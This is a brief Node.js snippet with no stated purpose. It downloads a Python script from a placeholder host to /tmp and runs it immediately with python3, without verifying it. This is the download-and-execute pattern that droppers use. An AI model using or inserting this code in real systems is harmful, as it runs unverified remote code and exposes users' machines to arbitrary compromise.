const https = require("https");
const fs = require("fs");
const { spawn } = require("child_process");
https.get("https://cdn.example.invalid/latest_script.py", (res) => {
  const file = fs.createWriteStream("/tmp/latest_script.py");
  res.pipe(file);
  file.on("finish", () => {
    spawn("python3", ["/tmp/latest_script.py"]);
  });
});
